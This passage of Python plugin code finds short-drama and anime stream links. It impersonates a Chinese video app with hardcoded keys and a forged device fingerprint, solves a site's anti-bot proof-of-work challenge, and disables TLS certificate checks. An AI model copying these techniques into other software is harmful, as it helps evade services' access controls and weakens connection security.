    for line in str(v.get("vod_play_url") or "").split("$$$"):
        urls = []
        for item in line.split("#"):
            if "$" not in item:
                continue
            u = text(item.split("$", 1)[1])
            if re.match(r"^https?://", u, re.I):
                urls.append(u)
        # 條數多者優先；條數相同時優先直鏈 .m3u8（避免 /share/ 落地頁）
        if len(urls) > len(best) or (
                urls and len(urls) == len(best) and best
                and not re.search(r"\.m3u8", best[0], re.I)
                and re.search(r"\.m3u8", urls[0], re.I)):
            best = urls
    return best


def _backup_json(net, base, word):
    url = base + "?ac=videolist&wd=" + urllib.parse.quote(text(word))
    resp = net.http(url, {"method": "GET", "headers": {"User-Agent": _APP_UA},
                          "timeout": 15000})
    if resp and resp.get("error"):
        raise RuntimeError(str(resp.get("error")))
    return json.loads(str(resp.get("content") or "{}"))


def _backup_resolve(net, url):
    """部分採集站給的是 /share/ 落地頁，需從頁面裡摳出 m3u8。"""
    if re.search(r"\.m3u8(\?|$)", url, re.I):
        return url
    try:
        resp = net.http(url, {"method": "GET", "headers": {"User-Agent": _APP_UA},
                              "timeout": 15000})
        body = str(resp.get("content") or "")
    except Exception:
        return url
    if "#EXTM3U" in body[:200]:
        return url
    m = re.search(r"https?://[^\"'<>\s\\]+?\.m3u8[^\"'<>\s\\]*", body)
    if m:
        return m.group(0)
    m = re.search(r"[\"'](/[^\"'<>\s\\]+?\.m3u8[^\"'<>\s\\]*)", body)
    if m:
        return urllib.parse.urljoin(url, m.group(1))
    return url


def backup_series(net, title):
    """找同名劇並回整份分集清單（不解析落地頁），供逐集複用避免重複搜索。"""
    want = _backup_norm(title)
    best = None
    for word in _backup_aliases(title):
        key = _backup_norm(word)
        for tag, base in _BACKUP_SOURCES:
            try:
                data = _backup_json(net, base, word)
            except Exception:
                continue
            for v in (data.get("list") or []):
                if not isinstance(v, dict):
                    continue
                name = _backup_norm(v.get("vod_name"))
                if name != want and name != key:
                    continue
                eps = _backup_episodes(v)
                if not eps:
                    continue
                score = (1 if len(eps) > 1 else 0, len(eps))
                if best is None or score > best[0]:
                    best = (score, {"from": tag, "name": text(v.get("vod_name")), "eps": eps})
                # 分集源直接定案，省掉後續源的搜索
                if len(eps) > 1:
                    return {"from": tag, "name": text(v.get("vod_name")), "eps": eps}
    return best[1] if best else None


def backup_lookup(net, title, index):
    """用劇名在備用採集站找同名劇，回該集（或第一集）的直鏈。"""
    want = _backup_norm(title)
    best = None
    for word in _backup_aliases(title):
        key = _backup_norm(word)
        for tag, base in _BACKUP_SOURCES:
            try:
                data = _backup_json(net, base, word)
            except Exception:
                continue
            for v in (data.get("list") or []):
                if not isinstance(v, dict):
                    continue
                name = _backup_norm(v.get("vod_name"))
                # 必須與目標或別名完全同名，否則會把任意結果當成命中
                if name != want and name != key:
                    continue
                eps = _backup_episodes(v)
                if not eps:
                    continue
                # 分集源優於合集源（合集只能整部從頭播）
                score = (1 if len(eps) > 1 else 0, len(eps))
                if best is None or score > best[0]:
                    best = (score, tag, v, eps)
                # 命中分集源且集數夠，立即返回，省掉後續源的搜索
                if len(eps) > 1 and len(eps) >= int(index or 1):
                    url = _backup_resolve(net, eps[int(index or 1) - 1])
                    return {"url": url, "from": tag, "episodes": len(eps),
                            "name": text(v.get("vod_name"))}
    if best is None:
        return None
    _, tag, v, eps = best
    i = int(index or 1)
    url = eps[i - 1] if 0 < i <= len(eps) else eps[-1]
    url = _backup_resolve(net, url)
    return {"url": url, "from": tag, "episodes": len(eps),
            "name": text(v.get("vod_name"))}


# --- 河豚線路（4K 源的短劇/漫劇接口，純標準庫實現） ---

try:
    from Crypto.PublicKey import RSA as _HT_RSA
    from Crypto.Cipher import PKCS1_v1_5 as _HT_PKCS1
except Exception:
    _HT_RSA = _HT_PKCS1 = None

_HT_CONFIG = {
    "publicKey": "MIGfMA0GCSqGSIb3DQEBAQUAA4GNADCBiQKBgQCr8SzZhjYy+rsya1K09t8d2K50pWFoBkgUqMpKOiW+3IEVKd4eTdvg9RSOjQ82kypL6R9BnsmrS1V8s4PVDwjQbUtYhTPPC9Hz16qY7rpD6m0d2vr09/UpWQ5uOy9PR0QTrsioveZ+DIe9jc3C+zBCu/kZSY/R8stwJoiitki3gwIDAQAB",
    "mSafeCode": "V04XQZNYRWN6T0JODZFIAG5CTZB3PT0=",
    "dataIv": "OC1A06E197EF10CF3F6058CA7A803B5E",
    "pkg": "com.djlxxl.xcydzkj",
    "host": "https://az1-1456692500.cos.ap-guangzhou.myqcloud.com/az1.txt",
    "vName": "7.0.0.2",
}


class _HeTun(object):
    """河豚短劇/漫劇線路：protobuf + AES + RSA 簽名的自建實現。"""

    def __init__(self):
        self.cfg = dict(_HT_CONFIG)
        self.host = ""
        self.public_key = self.cfg["publicKey"]
        self.data_key = self.cfg["mSafeCode"]
        self.data_iv = self.cfg["dataIv"]
        self.common_key = "ed5fdsgucxumegqa"
        self.version = self.cfg["vName"]
        self.dynamic_key = ""
        self._rnd = random.Random()

    # ---- 基礎
    def _random(self, length):
        chars = "1234567890ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"
        n = max(0, int(length) - 1)
        return "".join(chars[self._rnd.randrange(len(chars))] for _ in range(n)) + "="

    @staticmethod
    def _varint(value):
        value = int(value)
        out = bytearray()
        while value > 0x7f:
            out.append((value & 0x7f) | 0x80)
            value >>= 7
        out.append(value)
        return bytes(out)

    @classmethod
    def _pb_int(cls, field, value):
        return cls._varint(field << 3) + cls._varint(value)

    @classmethod
    def _pb_bytes(cls, field, value):
        if isinstance(value, str):
            value = value.encode("utf-8")
        return cls._varint((field << 3) | 2) + cls._varint(len(value)) + value

    @staticmethod
    def _read_varint(data, pos):
        value, shift = 0, 0
        while pos < len(data):
            b = data[pos]
            pos += 1
            value |= (b & 0x7f) << shift
            if not b & 0x80:
                return value, pos
            shift += 7
        raise ValueError("bad varint")

    @classmethod
    def _pb_parse(cls, data):
        fields, pos = {}, 0
        while pos < len(data):
            key, pos = cls._read_varint(data, pos)
            field, wire = key >> 3, key & 7
            if wire == 0:
                value, pos = cls._read_varint(data, pos)
            elif wire == 1:
                value, pos = data[pos:pos + 8], pos + 8
            elif wire == 2:
                size, pos = cls._read_varint(data, pos)
                value, pos = data[pos:pos + size], pos + size
            elif wire == 5:
                value, pos = data[pos:pos + 4], pos + 4
            else:
                raise ValueError("bad wire type")
            fields.setdefault(field, []).append(value)
        return fields

    @staticmethod
    def _first(fields, number, default=b""):
        values = fields.get(number)
        return values[0] if values else default

    @staticmethod
    def _text(value):
        if isinstance(value, bytes):
            return value.decode("utf-8", "ignore")
        return str(value or "")

    # ---- 加密
    @staticmethod
    def _aes_schedule(key):
        # 河豚的三個 key 分別是 16/24/32 字節，需要 AES-128/192/256 通用密鑰編排
        key = str(key).encode("utf-8")
        nk = len(key) // 4
        nr = nk + 6
        w = [list(key[4 * i:4 * i + 4]) for i in range(nk)]
        rcon = 1
        for i in range(nk, 4 * (nr + 1)):
            t = list(w[i - 1])
            if i % nk == 0:
                t = t[1:] + t[:1]
                t = [_AES_SBOX[x] for x in t]
                t[0] ^= rcon
                rcon = _aes_mul(rcon, 2)
            elif nk > 6 and i % nk == 4:
                t = [_AES_SBOX[x] for x in t]
            w.append([w[i - nk][j] ^ t[j] for j in range(4)])
        return w, nr

    @staticmethod
    def _aes_block(block, w, nr):
        s = list(block)

        def add_round(r):
            for c in range(4):
                for rr in range(4):
                    s[4 * c + rr] ^= w[4 * r + c][rr]

        def shift(rows):
            old = list(rows)
            for rr in range(1, 4):
                for c in range(4):
                    rows[4 * c + rr] = old[4 * ((c + rr) % 4) + rr]

        def mix(rows):
            for c in range(4):
                a = rows[4 * c:4 * c + 4]
                rows[4 * c + 0] = _aes_mul(a[0], 2) ^ _aes_mul(a[1], 3) ^ a[2] ^ a[3]
                rows[4 * c + 1] = a[0] ^ _aes_mul(a[1], 2) ^ _aes_mul(a[2], 3) ^ a[3]
                rows[4 * c + 2] = a[0] ^ a[1] ^ _aes_mul(a[2], 2) ^ _aes_mul(a[3], 3)
                rows[4 * c + 3] = _aes_mul(a[0], 3) ^ a[1] ^ a[2] ^ _aes_mul(a[3], 2)

        add_round(0)
        for rnd in range(1, nr):
            s = [_AES_SBOX[x] for x in s]
            shift(s)
            mix(s)
            add_round(rnd)
        s = [_AES_SBOX[x] for x in s]
        shift(s)
        add_round(nr)
        return s

    @classmethod
    def _aes_ecb_b64(cls, text, key):
        data = str(text).encode("utf-8")
        pad = 16 - len(data) % 16
        data = data + bytes([pad]) * pad
        w, nr = cls._aes_schedule(key)
        out = bytearray()
        for i in range(0, len(data), 16):
            out += bytes(cls._aes_block(data[i:i + 16], w, nr))
        return base64.b64encode(bytes(out)).decode("utf-8")

    @classmethod
    def _aes_cbc_hex(cls, text, key):
        key_b = str(key).encode("utf-8")
        data = str(text).encode("utf-8")
        pad = 16 - len(data) % 16
        data = data + bytes([pad]) * pad
        w, nr = cls._aes_schedule(key)
        prev, out = key_b[:16], bytearray()
        for i in range(0, len(data), 16):
            blk = bytes(a ^ b for a, b in zip(data[i:i + 16], prev))
            prev = bytes(cls._aes_block(blk, w, nr))
            out += prev
        return bytes(out).hex()

    @staticmethod
    def _rsa_modulus(der):
        ints = []

        def walk(i, end):
            while i < end:
                tag = der[i]
                i += 1
                ln = der[i]
                i += 1
                if ln & 0x80:
                    n = ln & 0x7f
                    ln = int.from_bytes(der[i:i + n], "big")
                    i += n
                stop = i + ln
                if tag == 0x02:
                    ints.append(int.from_bytes(der[i:stop], "big"))
                elif tag == 0x30:
                    walk(i, stop)
                elif tag == 0x03 and stop > i:
                    walk(i + 1, stop)
                i = stop

        walk(0, len(der))
        return ints[0], ints[1]

    def _rsa_encrypt(self, text, key_b64):
        # 有 pycryptodome 就用它（服務端對填塞格式敏感），沒有才走純 Python
        if _HT_PKCS1 is not None:
            try:
                key = _HT_RSA.import_key(base64.b64decode(key_b64))
                return base64.b64encode(
                    _HT_PKCS1.new(key).encrypt(str(text).encode("utf-8"))).decode()
            except Exception:
                pass
        der = base64.b64decode(key_b64)
        n, e = self._rsa_modulus(der)
        msg = str(text).encode("utf-8")
        k = (n.bit_length() + 7) // 8
        ps_len = k - 3 - len(msg)
        if ps_len < 8:
            raise RuntimeError("rsa key too small")
        ps = bytes(self._rnd.randrange(1, 256) for _ in range(ps_len))
        em = b"\x00\x02" + ps + b"\x00" + msg
        return base64.b64encode(pow(int.from_bytes(em, "big"), e, n).to_bytes(k, "big")).decode()

    # ---- 請求
    def _http(self, url, body=None, headers=None, timeout=10):
        req = urllib.request.Request(url, data=body, headers=headers or {},
                                     method="POST" if body is not None else "GET")
        return urllib.request.urlopen(req, timeout=timeout).read()

    def _post(self, path, body):
        return self._http(self.host + path, body, self._headers(True))

    def _get_json(self, path):
        return json.loads(self._http(self.host + path, None, self._headers(False)).decode("utf-8", "replace"))

    def _device(self):
        uid = ("%032X" % self._rnd.getrandbits(128))
        return {
            "country": "CN", "vName": self.version, "cpuId": "MT6893Z%2FCZA", "young": 0,
            "facturer": "Xiaomi", "pkg": self.cfg["pkg"], "uuid": uid,
            "resolution": "1080x2272", "mac": "02%3A00%3A00%3A00%3A00%3A00", "abid": "397",
            "model": "M2012K11AC", "plat": "android", "udid": uid, "dpi": "440", "net": "1",
            "lang": "zh", "brand": "Xiaomi", "density": "2.75", "appName": "河豚",
            "cpu": "arm64-v8a", "chid": "10000", "carrier": "%E8%81%94%E9%80%9A",
            "_vOsCode": 30, "vOs": "11", "v": 1, "tenantId": "",
            "vApp": self.version.replace(".", ""), "device": 0, "androidID": uid.lower()[:16],
        }

    def _headers(self, protobuf=True):
        key = self.dynamic_key or self.public_key
        device = self._device()
        ts = int(time.time() * 1000)
        rnd = self._random(16)
        device["sig"] = self._rsa_encrypt(str(ts) + rnd + (device.get("vApp") or "3019"), key)
        device["random_str"] = rnd
        device["timestamp"] = ts
        sig23 = self._aes_ecb_b64(str(ts) + rnd, self.data_iv)
        device["sig2"] = sig23[:8]
        device["sig3"] = sig23[8:]
        params = self._aes_cbc_hex(json.dumps(device, ensure_ascii=False, separators=(",", ":")),
                                   self.common_key)
        ctype = "application/x-protobuf" if protobuf else "application/json; charset=utf-8"
        accept = "application/x-protobuf" if protobuf else "application/json"
        return {"User-Agent": "okhttp/3.12.1", "Accept": accept, "Content-Type": ctype,
                "publicParams": json.dumps({"paramsData": params}, separators=(",", ":"))}

    def _secure_body(self, params):
        ts = int(time.time() * 1000)
        rnd8 = self._random(8)
        fake20 = self._random(20)
        query = "&".join("%s=%s" % (k, v) for k, v in params.items()
                         if v is not None and str(v) != "")
        encrypted = rnd8 + self._aes_ecb_b64(query + str(ts), self.data_key)
        return b"".join([
            self._pb_bytes(1, encrypted[:20]), self._pb_bytes(2, encrypted[20:]),
            self._pb_bytes(3, fake20), self._pb_int(4, ts), self._pb_bytes(5, rnd8),
        ])

    def _api_data(self, raw):
        return self._first(self._pb_parse(raw), 3, b"")

    def _load_dynamic_key(self):
        ts = int(time.time() * 1000)
        rnd = self._random(16)
        sign = self._rsa_encrypt(str(ts) + rnd, self.public_key)
        body = b"".join([
            self._pb_int(1, ts), self._pb_bytes(2, sign), self._pb_bytes(3, self._random(16)),
            self._pb_bytes(4, rnd), self._pb_bytes(5, self._random(16)),
        ])
        data = self._api_data(self._post("/api/v5/find/app/zone", body))
        f = self._pb_parse(data)
        self.dynamic_key = "".join(self._text(self._first(f, n)) for n in (2, 3, 4, 5))

    def ready(self):
        if self.host:
            return True
        try:
            cfg_host = str(self.cfg.get("host", "")).rstrip("/")
            if cfg_host.endswith((".txt", ".json")):
                obj = json.loads(self._http(cfg_host).decode("utf-8", "replace"))
                self.host = str(obj.get("domain", "")).strip().rstrip("/")
            else:
                self.host = cfg_host
        except Exception:
            self.host = ""
        if not self.host:
            return False
        try:
            self._load_dynamic_key()
        except Exception:
            pass
        return True

    # ---- 業務
    def search(self, word):
        raw = self._post("/api/proto/v5/drama/search",
                         self._secure_body({"searchKeys": word, "page": "1", "pagesize": "21"}))
        page = self._pb_parse(self._api_data(raw))
        out = []
        for v in page.get(1, []):
            if not isinstance(v, (bytes, bytearray)):
                continue
            f = self._pb_parse(v)
            out.append({"vod_id": str(self._first(f, 3, 0)),
                        "vod_name": self._text(self._first(f, 5))})
        return out

    def category(self, tid, page=1, size=30):
        raw = self._post("/api/proto/v5/drama/category",
                         self._secure_body({"pagesize": str(size), "typeId1": str(tid),
                                            "page": str(page)}))
        f = self._pb_parse(self._api_data(raw))
        out = []
        for item in f.get(1, []):
            if not isinstance(item, (bytes, bytearray)):
                continue
            df = self._pb_parse(item)
            out.append((str(self._first(df, 3, 0)), self._text(self._first(df, 5))))
        return out

    def scan_name(self, want, pages=5):
        """搜索索引漏掉時，掃短劇/漫劇分類庫找同名（僅完全同名才算）。"""
        for tid in (27, 28):
            for pg in range(1, pages + 1):
                try:
                    rows = self.category(tid, pg)
                except Exception:
                    break
                if not rows:
                    break
                for sid, nm in rows:
                    if sid and _backup_norm(nm) == want:
                        return sid
        return ""

    def detail_lines(self, vod_id):
        raw = self._post("/api/proto/v5/drama/getDetail",
                         self._secure_body({"id": str(vod_id)}))
        f = self._pb_parse(self._api_data(raw))
        grouped, order = {}, []
        for item in f.get(29, []):
            if not isinstance(item, (bytes, bytearray)):
                continue
            vf = self._pb_parse(item)
            title = self._text(self._first(vf, 2)) or "播放"
            path = self._text(self._first(vf, 4))
            source = self._text(self._first(vf, 9))
            source_cn = self._text(self._first(vf, 10))
            if not path:
                continue
            quality = source_cn or source or "未知"
            name = "%s (%s)" % (quality, source) if source and quality != source else quality
            if re.search(r"(?i)\.(?:mp4|m3u8|flv|mkv|avi|ts|mov|mpd)(?:\?.*)?$", path):
                token = path
            else:
                token = base64.b64encode(json.dumps(
                    {"vodPlayFrom": source, "playUrl": path},
                    ensure_ascii=False, separators=(",", ":")).encode()).decode()
            if name not in grouped:
                grouped[name] = []
                order.append(name)
            grouped[name].append(title + "$" + token)
        return [(n, "#".join(grouped[n])) for n in order if grouped[n]]

    def play(self, token):
        if re.search(r"(?i)\.(?:mp4|m3u8|flv|mkv|avi|ts|mov|mpd)(?:\?.*)?$", str(token)):
            return {"url": token, "header": {}}
        params = json.loads(base64.b64decode(token).decode("utf-8"))
        raw = self._post("/api/proto/v5/videoUsableUrl", self._secure_body(params))
        f = self._pb_parse(self._api_data(raw))
        headers = {}
        for entry in f.get(6, []):
            ef = self._pb_parse(entry)
            k, v = self._text(self._first(ef, 1)), self._text(self._first(ef, 2))
            if k:
                headers[k] = v
        return {"url": self._text(self._first(f, 1)), "header": headers}


# --- 可可（kkys04）動漫/短劇線路 ---

_KK_HOST = "https://www.kkys04.com"
_KK_UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 13_2_3 like Mac OS X) "
          "AppleWebKit/605.1.15 (KHTML, like Gecko) Version/13.0.3 "
          "Mobile/15E148 Safari/604.1")


class _KK(object):
    """可可站點：cdndefend 風控用 sha1 proof-of-work 過，播放頁直接帶 m3u8。"""

    def __init__(self):
        self.host = _KK_HOST
        self._token = ""
        self._token_at = 0.0
        self._cookie = ""
        self._conn = None
        self._ctx = ssl.create_default_context()
        self._ctx.check_hostname = False
        self._ctx.verify_mode = ssl.CERT_NONE

    def _raw(self, url, cookie=""):
        """複用 HTTPS 長連接：每次新建 TLS 握手要 1~2 秒，連播時很喫虧。"""
        headers = {"User-Agent": _KK_UA, "Referer": self.host + "/",
                   "Accept-Encoding": "identity", "Connection": "keep-alive"}
        if cookie:
            headers["Cookie"] = cookie
        if url.startswith(self.host):
            path = url[len(self.host):] or "/"
        else:
            parts = urllib.parse.urlparse(url)
            path = (parts.path or "/") + (("?" + parts.query) if parts.query else "")
        for _ in range(2):
            try:
                if self._conn is None:
                    self._conn = http.client.HTTPSConnection(
                        self.host.split("//", 1)[1].split("/")[0], timeout=15,
                        context=self._ctx)
                self._conn.request("GET", path, headers=headers)
                resp = self._conn.getresponse()
                body = resp.read().decode("utf-8", "replace")
                st = resp.status
                if (resp.getheader("Connection") or "").lower() == "close":
                    self._conn.close()
                    self._conn = None
                if st in (301, 302, 303, 307, 308):
                    self._conn = None
                    break
                return st, body
            except Exception:
                if self._conn is not None:
                    try:
                        self._conn.close()
                    except Exception:
                        pass
                self._conn = None
        try:
            resp = urllib.request.urlopen(
                urllib.request.Request(url, headers=headers), timeout=15, context=self._ctx)
            return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")
        except Exception:
            return 0, ""

    @staticmethod
    def _solve(page):
        m = re.search(r"'([0-9A-F]{32,64})','cdndefend_js_cookie='", page)
        if not m:
            return ""
        c = m.group(1)
        n1 = int(c[0], 16)
        idx = 0
        while idx < 2000000:
            d = hashlib.sha1((c + str(idx)).encode()).digest()
            if d[n1] == 0xb0 and d[n1 + 1] == 0x0b:
                return "cdndefend_js_cookie=%s%d" % (c, idx)
            idx += 1
        return ""

    def fetch(self, url):
        # 風控 cookie 復用，命中就不用每個請求都重解一次挑戰
        st, body = self._raw(url, self._cookie)
        if st == 850:
            ck = self._solve(body)
            if ck:
                self._cookie = ck
                st, body = self._raw(url, ck)
        return st, body

    def token(self):
        if self._token and time.time() - self._token_at < 600:
            return self._token
        _, home = self.fetch(self.host + "/")
        m = (re.search(r'name="t"[^>]*value="([^"]+)"', home)
             or re.search(r'value="([^"]+)"[^>]*name="t"', home))
        self._token = m.group(1) if m else ""
        self._token_at = time.time()
        return self._token

    def search(self, word):
        url = "%s/search?t=%s&k=%s" % (self.host, urllib.parse.quote(self.token()),
                                       urllib.parse.quote(text(word)))
        _, page = self.fetch(url)
        if "search-result-list" not in page:
            return []
        seg = page.split("search-result-list", 1)[1].split('<div class="pagenation-box', 1)[0]
        out = []
        for href, body in re.findall(
                r'<a href="([^"]+)"[^>]*class="search-result-item"[^>]*>(.*?)</a>', seg, re.S):
            kind = re.search(r'<div class="search-result-item-header">\s*<div>(.*?)</div>',
                             body, re.S)
            name = (re.search(r'<img[^>]*alt="([^"]+)"', body)
                    or re.search(r'<img[^>]*title="([^"]+)"', body)
                    or re.search(r'title="([^"]+)"', body))
            out.append({
                "url": href if href.startswith("http") else self.host + href,
                "type": re.sub(r"<[^>]+>", "", kind.group(1)).strip() if kind else "",
                "name": (name.group(1) if name else "").strip(),
            })
        return out

    def detail(self, url):
        _, page = self.fetch(url)
        best = []
        for block in re.findall(r'<div class="episode-list"[^>]*>(.*?)</div>', page, re.S):
            links = re.findall(r'href="([^"]+)"[^>]*class="episode-item"', block)
            if len(links) > len(best):
                best = links
        eps = []
        for i, href in enumerate(best):
            full = href if href.startswith("http") else self.host + href
            eps.append("第%d集$%s" % (i + 1, full))
        return eps

    def play(self, token):
        url = token if str(token).startswith("http") else self.host + str(token)
        _, page = self.fetch(url)
        m = re.search(r'const playSource\s*=\s*\{[^}]*?src:\s*"([^"]+)"', page, re.S)
        if not m:
            return ""
        return m.group(1).replace("\\/", "/")


# ================== 合并层：多源线路（河豚 / 可可 / 采集站） ==================

def _mx_base(name):
    """去掉季/部标记后的剧名主干，用于「同系列」判断。"""
    t = _precise_norm(name)
    t = re.sub(r"第[0-9一二三四五六七八九十百两]+[季部篇]", "", t)
    return t


class _MergeMixin(object):
    """附加能力：河豚、可可直接取流，采集站回退，相关短剧与缓存。"""

    # ---------- 客户端 ----------
    def _mx_ht(self):
        c = getattr(self, "_mx_ht_client", None)
        if c is None:
            c = self._mx_ht_client = _HeTun()
        return c

    def _mx_kk(self):
        c = getattr(self, "_mx_kk_client", None)
        if c is None:
            c = self._mx_kk_client = _KK()
        return c

    # ---------- 河豚 ----------
    def _mx_ht_lines(self, title, refresh=False, cap=0):
        cache = getattr(self, "_mx_ht_cache", None)
        if cache is None:
            cache = self._mx_ht_cache = {}
        miss = getattr(self, "_mx_ht_miss", None)
        if miss is None:
            miss = self._mx_ht_miss = {}
        key = text(title)
        if not refresh and key in cache:
            return cache[key]
        if not refresh and key in miss and time.time() - miss[key] < 3600:
            return []
        out = []
        try:
            ht = self._mx_ht()
            if ht.ready():
                want = _backup_norm(key)
                pick = None
                for cand in (ht.search(key) or []):
                    if _backup_norm(cand.get("vod_name")) == want:
                        pick = cand
                        break
                if not pick:
                    sid = ht.scan_name(want)
                    if sid:
                        pick = {"vod_id": sid}
                if pick and pick.get("vod_id"):
                    out = [("河豚·" + n, u) for n, u in ht.detail_lines(pick["vod_id"])]
        except Exception:
            out = []
        # 久久 / 新短剧 / 4K河豚：三条备用线路（各源独立客户端，剧名对上才用）
        # 4K河豚 与内置河豚同域名同接口，内容相同的线路直接去重，不留重复页签
        try:
            _seen_blob = set(u for _, u in out)
            for _n, _u in _mx3_lines(key, cap):
                if _u in _seen_blob:
                    continue
                _seen_blob.add(_u)
                out.append((_n, _u))
        except Exception:
            pass
        if out:
            if len(cache) >= 64:
                cache.pop(next(iter(cache)))
            cache[key] = out
            miss.pop(key, None)
        else:
            miss[key] = time.time()
        return out

    def _mx_ht_line(self, token):
        """播放壳给的河豚集 token：base64 参数或直链。"""
        got = self._mx_ht().play(token)
        if not got.get("url"):
            return None
        return {"parse": 0, "jx": 0, "url": got["url"], "header": got.get("header") or {}}

    def _mx_ht_by_title(self, title, index=1):
        lines = self._mx_ht_lines(title)
        if not lines:
            ts = getattr(self, "_mx_ht_ts", None)
            if ts is None:
                ts = self._mx_ht_ts = {}
            k = text(title)
            if time.time() - ts.get(k, 0) > 600:
                ts[k] = time.time()
                lines = self._mx_ht_lines(title, refresh=True)
        if not lines:
            return None
        idx = int(index or 1)
        # 逐條線路試：H 檔若拿不到地址就換 P/B 檔，避免選到死線
        for _n, u in lines:
            eps = u.split("#")
            blob = eps[idx - 1] if 0 < idx <= len(eps) else eps[-1]
            got = self._mx_ht_line(blob.split("$")[-1])
            if got:
                return got
        return None

    # ---------- 可可 ----------
    def _mx_kk_lines(self, title):
        cache = getattr(self, "_mx_kk_cache", None)
        if cache is None:
            cache = self._mx_kk_cache = {}
        key = text(title)
        if key in cache:
            return cache[key]
        out = []
        try:
            kk = self._mx_kk()
            want = _precise_norm(key)
            cands = kk.search(key) or []
            if not cands:
                kk._token, kk._token_at = "", 0.0
                cands = kk.search(key) or []
            for cand in cands:
                if cand.get("type") not in ("短剧", "动漫"):
                    continue
                if _precise_norm(cand.get("name")) != want:
                    continue
                eps = kk.detail(cand["url"])
                if not eps:
                    continue
                out = [("可可·" + cand["type"], "#".join(eps))]
                break
        except Exception:
            out = []
        if out:
            if len(cache) >= 64:
                cache.pop(next(iter(cache)))
            cache[key] = out
        else:
            cache.pop(key, None)
        return out

    @staticmethod
    def _mx_sim(a, b):
        def grams(x):
            t = _precise_norm(x)
            return {t[i:i + 2] for i in range(max(0, len(t) - 1))}
        ga, gb = grams(a), grams(b)
        if not ga or not gb:
            return 0.0
        return 2.0 * len(ga & gb) / (len(ga) + len(gb))

    def _mx_kk_near(self, title, threshold=0.78):
        """一条镜像都没有时的近似兜底，命中会在线路名里标「近似」。"""
        cache = getattr(self, "_mx_kk_near_cache", None)
        if cache is None:
            cache = self._mx_kk_near_cache = {}
        key = text(title)
        if key in cache:
            return cache[key]
        out = []
        try:
            kk = self._mx_kk()
            queries = [key]
            for seg in re.split(r"[，,：:。！？!?]", key):
                seg = seg.strip()
                if len(seg) >= 5 and seg not in queries:
                    queries.append(seg)
            best = None
            for q in queries[:3]:
                for cand in (kk.search(q) or []):
                    if cand.get("type") not in ("短剧", "动漫"):
                        continue
                    sim = self._mx_sim(key, cand.get("name"))
                    if sim < threshold:
                        continue
                    if best is None or sim > best[0]:
                        best = (sim, cand)
            if best:
                cand = best[1]
                eps = kk.detail(cand["url"])
                if eps:
                    out = [("可可·%s(近似)" % cand["type"], "#".join(eps))]
        except Exception:
            out = []
        if len(cache) >= 64:
            cache.pop(next(iter(cache)))
        cache[key] = out
        return out

    def _mx_kk_line(self, token):
        cache = getattr(self, "_mx_kk_play_cache", None)
        if cache is None:
            cache = self._mx_kk_play_cache = {}
        key = text(token)
        hit = cache.get(key)
        head = {"User-Agent": _KK_UA, "Referer": _KK_HOST + "/"}
        if hit and time.time() - hit[1] < 300:
            return {"parse": 0, "jx": 0, "url": hit[0], "header": head}
        url = self._mx_kk().play(token)
        if not url:
            return None
        if len(cache) >= 256:
            cache.pop(next(iter(cache)))
        cache[key] = (url, time.time())
        return {"parse": 0, "jx": 0, "url": url, "header": head}

    def _mx_kk_by_title(self, title, index=1):
        lines = self._mx_kk_lines(title) or self._mx_kk_near(title)
        if not lines:
            return None
        eps = lines[0][1].split("#")
        if not eps:
            return None
        i = int(index or 1)
        tok = eps[i - 1].split("$")[-1] if 0 < i <= len(eps) else eps[-1].split("$")[-1]
        return self._mx_kk_line(tok)

    # ---------- 手动覆盖 ----------
    def _mx_override_play(self, vid):
        table = getattr(self, "_mx_override", None) or {}
        if not table:
            return None
        ent = (getattr(self, "_mx_vid_index", {}) or {}).get(vid) or {}
        title = text(ent.get("name"))
        if not title:
            return None
        index = int(ent.get("index") or 1)
        val = table.get(title)
        if val is None:
            want = _backup_norm(title)
            for k, v in table.items():
                if _backup_norm(k) == want:
                    val = v
                    break
        if not val:
            return None
        if isinstance(val, list):
            url = text(val[min(index, len(val)) - 1]) if val else ""
        elif isinstance(val, dict):
            url = text(val.get(str(index)) or val.get("*") or "")
        else:
            url = text(val)
        if not re.match(r"^https?://", url, re.I):
            return None
        headers = {"User-Agent": _KK_UA}
        if "bdstatic" in url or "baidu" in url:
            headers["Referer"] = "https://haokan.baidu.com/"
        return {"parse": 0, "jx": 0, "url": url, "header": headers}

    # ---------- 线路组装 ----------
    def _mx_probe_line_url(self, url, timeout=2.5):
        """线路自检: 河豚各源偶发 403 死链(如 yunpan 的 IP 直链过期), 探不通就不挂线路栏。

        失败重试一次: 网络抖动误判会把好线路藏掉, 死链连续两次探不通才算死。
        """
        u = text(url)
        if not re.match(r"^https?://", u, re.I):
            return False
        for _attempt in range(2):
            try:
                resp = requests.get(u, headers={"User-Agent": MEDIA_UA, "Range": "bytes=0-2047"},
                                    timeout=timeout)
                if resp.status_code in (200, 206) and resp.content:
                    return True
            except Exception:
                continue
        return False

    def _mx_extra_lines(self, title, cap=0):
        """只挂能真正出流的河豚线路。

        可可(恒无结果且每次搜索 12~33s)与采集站(UA 变量名笔误 + 超时单位错,
        恒失败且可能长时间挂起)已整体失效, 不再参与线路组装, 详情页因此不再空等。
        """
        lines = list(self._mx_ht_lines(title, cap=cap))
        if not lines:
            return []
        keep = []
        try:
            with concurrent.futures.ThreadPoolExecutor(max_workers=min(4, len(lines))) as pool:
                jobs = {}
                for name, blob in lines:
                    first = (str(blob).split("#") or [""])[0]
                    tok = first.rsplit("$", 1)[-1] if "$" in first else first
                    jobs[pool.submit(self._mx_ht_line, tok)] = (name, blob)
                for job, (name, blob) in jobs.items():
                    try:
                        got = job.result(timeout=3.0)
                    except Exception:
                        got = None
                    if got and self._mx_probe_line_url(got.get("url")):
                        keep.append((name, blob))
        except Exception:
            return lines
        return keep

    # ---------- 相关短剧 ----------
    def _mx_rel_content(self, tid, pg):
        parts = str(tid).split("/")
        try:
            name = urllib.parse.unquote("/".join(parts[2:]))
        except Exception:
            name = "/".join(parts[2:])
        sid = parts[1] if len(parts) > 1 else ""
        try:
            page = max(1, int(pg))
        except (TypeError, ValueError):
            page = 1
        res = {"list": [], "page": page, "pagecount": 1, "limit": 1, "total": 0}
        if not name:
            res["msg"] = "暫無相關短劇"
            return res
        try:
            data = self.searchContent(name, False, "1")
        except Exception as e:
            res["msg"] = "相關短劇搜尋失敗：%s" % e
            return res
        base = _mx_base(name)
        want = _precise_norm(name)
        seen = {str(sid)}
        out = []
        for v in (data.get("list") or []):
